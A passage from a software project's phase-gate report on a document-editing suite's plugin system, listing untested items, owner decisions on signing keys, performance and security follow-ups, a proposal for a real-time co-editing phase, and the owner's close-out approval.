  run against the evil fixtures. The UI Automation click of `fields-desktop.py` locates the button through AccessKit; the scale it applies is a
  few points off (the click still landed), so a different DPI may need a look.
- **Docserver Docker rehearsal**: not run (Docker Desktop was not running; not requested).
- **wasmtime and V8 themselves**: we test our boundary, not the runtimes (PLAN §10). The new wasmtime advisories of this week show the
  runtime moves: the pin must follow the 48 LTS patch releases (`cargo deny` catches them).
- **Phase-6 needs two of the fixes too**: RUSTSEC-2026-0662 (`p521`, pdfcraft/0928 and 0929) and the `rec.suspect` catalog row are on
  `phase-6` as well; carried here on `p7-gate`, so they must be redone on `phase-6` (fixes flow forward only).
- **Machine folder (M8)**: the closed policy when `ProgramData\<product>` exists but is not admin-owned was tested with a user-made folder;
  an installed MSI (with its `icacls` actions) was still never run.
- **Loss-rate trend (Phase 8)**: not re-measured for this gate.

## 8. Decisions for the owner

| # | Decision | Recommendation |
|---|---|---|
| 1 | **The Phase 7 gate ("go")** | **Go**: both gate items hold on web, desktop and the Android emulator on the current head, every High and Medium finding of the review is fixed with a test, full CI is green (section 5). Not a phone (as Phase 6 O2) |
| 2 | **The first-party signing key** (the project's Ed25519 key; `brand.toml [plugins] publisher_keys` is empty) | **Make it now, offline, as decided on 2026-11-06**, before any server use: until then the docserver refuses our own two plugins unless an admin signs them with an own key (`cargo xt plugin sign`) |
| 3a | **Plugin #1 speed, Latin to Cyrillic** (section 4: the end-to-end +10 % rule missed by 0.7-1.7 points in 2 of 3 runs; the command part passes; everything under 2 s) | **Accept**: the built-in stays the default (O6), the cost is a constant ~35 ms; optimising the wasm convert is a follow-up |
| 3 | **Sheets speed on very large sheets** (N1/N2 2026-11-11: the plugin adds about 3 us per text cell; over +50 ms from about 15,000 text cells, +0.3 s at 80,000) | **Accept for v1** (the built-in Transliterate stays the default, O6); a bulk path only if users run the plugin on such sheets |
| 4 | **The SDK sample plugin `template` ships in the APK, enabled** (`packaging/android/build.sh` packs every `plugins/*`; publisher "Example Publisher", `document = "none"`) | **Leave it out of the APK** (one line in `build.sh`); harmless, but it is not a product plugin |
| 5 | **Low findings L1-L17** | **After the gate, as Phase 7 follow-ups** on `phase-7`; none is exploitable beyond the plugin's own rights or needs a local writer of the user's files |
| 6 | **Next phase** | Section 9 |

## 9. Proposal for the next phase

The brief (`docs/BRIEF.md`) puts **Phase 9, real-time co-editing** after Phase 7; **Phase 8, fidelity hardening**, has no single gate and runs
continuously from Phase 3 (a loss-rate trend at every other gate). Proposal:

1. **Phase 9 kick-off: the spike only** (brief task 1): CRDT (yrs) versus OT on top of the command stream, measured on concurrent typing,
   formatting and table edits, bandwidth and latency, with three scripted clients for 10 minutes against the docserver (the exit-gate
   shape). Plan document first (`docs/phase9/PLAN.md`), as for every phase, and the owner's go before code. Priority stays fidelity ->
   mobile -> co-editing, so the spike must not take people from the two items below.
2. **Phase 8, continuous:** re-measure the loss-rate trend (`scripts/fidelity/run.py --directions all`, the nightly `fidelity-directions`)
   and report it with the Phase 9 plan; it was not re-run for this gate.
3. **Carry-overs:** the Phase 6 WP14 phone measurements (no phone yet), the signing keys (plugins, APK, MSI) for Phase 10, and the Low
   findings of section 2.


## 10. Close-out (owner "Go", 2026-12-12)

The owner answered **"Go" with every recommendation of section 8** (2026-12-12, together with the add-in 0.2.2 release and the Phase 6
recommendations). Phase 7 is closed; the current phase is **Phase 9** (plan `docs/phase9/PLAN.md` on `phase-9`).

- **Signing key (8.2):** the owner makes the first-party Ed25519 key offline (`cargo xt plugin keygen` on removable media) and sends only
  the public key for `brand.toml [plugins] publisher_keys`. Not received yet; until then our own plugins need an admin's key on a server.
- **Speed (8.3a, 8.3):** the ~35 ms Latin-to-Cyrillic plugin gap and the slowness on Sheets with more than ~15,000 text cells are accepted
  for v1.
- **SDK sample plugin (8.4):** to be left out of the APK, a Phase 7 follow-up on `phase-7`.
- **L1-L17 (8.5):** Phase 7 follow-ups on `phase-7`, merged forward.
- **After the gate:** phase-6 (`p6-gatefix`: p521 pdfcraft/0928-0929, catalog rows, deckcraft/0191, gridcraft/0196 tests) merged into
  phase-7 as `8a06d66a` + `9f8bbb10`; full CI on that head green except one shell spec that timed out on the slow disk in the full run
  and passed 35 of 35 rerun alone; 280 patches = 280 REGISTER rows.
